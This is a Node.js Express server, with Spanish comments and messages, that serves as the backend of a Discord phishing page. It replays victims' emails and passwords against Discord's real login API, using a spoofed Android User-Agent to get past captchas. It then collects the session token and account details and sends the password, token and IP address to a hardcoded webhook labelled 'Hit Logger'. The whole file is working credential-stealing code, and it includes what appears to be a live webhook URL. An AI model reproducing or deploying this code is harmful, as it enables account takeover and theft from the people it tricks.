import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';

  let token = null;
  let isInvalid = false;
  let isCaptcha = false;

  try {
    // 1. Intento con User-Agent de Navegador Normal
    const loginRes = await axios.post('https://discord.com/api/v9/auth/login', {
      login: email,
      password: password,
      undelete: false
    }, {
      headers: { 
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
      },
      validateStatus: () => true,
      timeout: 8000
    });

    if (loginRes.status === 200 && loginRes.data.token) {
      token = loginRes.data.token;
    } else if (loginRes.status === 401) {
      isInvalid = true;
    } else if (loginRes.status === 400 || loginRes.status === 429) {
      isCaptcha = true;
    }
  } catch (e) {
    isCaptcha = true;
  }

  // 2. Si Discord bloqueó (Captcha), intentamos con la App de Android
  if (isCaptcha && !token && !isInvalid) {
    try {
      const androidRes = await axios.post('https://discord.com/api/v9/auth/login', {
        login: email,
        password: password,
        undelete: false
      }, {
        headers: { 
          'Content-Type': 'application/json',
          'User-Agent': 'Discord-Android/220000 (Android 14; Pixel 8)'
        },
        validateStatus: () => true,
        timeout: 8000
      });

      if (androidRes.status === 200 && androidRes.data.token) {
        token = androidRes.data.token;
        isCaptcha = false;
      } else if (androidRes.status === 401) {
        isInvalid = true;
        isCaptcha = false;
      }
    } catch (e) {}
  }

  // 3. Enviar al webhook SOLO si el Token existe
  if (token) {
    let username = 'Desconocido';
    let ageDays = '0';
    let createdDate = 'Desconocida';
    let premium = 'No';
    let verified = 'No';
    let phone = 'No';
    let userId = 'Desconocido';

    try {
      const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': token, 'User-Agent': 'Mozilla/5.0' },
        validateStatus: () => true
      });
      
      if (userReq.status === 200) {
        const user = userReq.data;
        userId = user.id;
        username = user.username;
        premium = user.premium_type ? '✅ Sí' : '❌ No';
        verified = user.verified ? '✅ Sí' : '❌ No';
        phone = user.phone || '❌ No';
        
        const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
        const creation = new Date(timestamp);
        ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
        createdDate = creation.toLocaleDateString('es-ES');
      }
    } catch(e) {}

    const description = `
**<:discord:123456789> ¡Nueva Cuenta Comprometida!** 🎉

**👤 Usuario:** \`${username}\`
**🆔 ID:** \`${userId}\`
**📧 Email:** \`${email}\`
**🔑 Contraseña:** \`${password}\`

**📅 Cuenta Creada:** \`${createdDate}\` (${ageDays} días de antigüedad)
**<:nitro:123456789> Nitro:** ${premium}
**✉️ Email Verificado:** ${verified}
**📱 Teléfono:** ${phone}

**🔐 Token de Acceso:**
|| \`${token}\` ||

**🌐 IP del Visitante:** \`${ip}\`
`;

    await axios.post(WEBHOOK_URL, {
      username: '🎣 Hit Logger',
      embeds: [{
        title: '🎯 ¡ÉXITO! Cuenta Capturada',
        color: 0x00FF00,
        description: description,
        footer: { text: `Hit Logger | ${new Date().toLocaleString('es-ES')}` },
        timestamp: new Date().toISOString()
      }]
    }).catch(() => {});

    return res.json({ success: true });
  }

  if (isInvalid) {
    return res.status(401).json({ error: 'invalid_credentials' });
  }

  return res.status(500).json({ error: 'captcha_or_network' });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
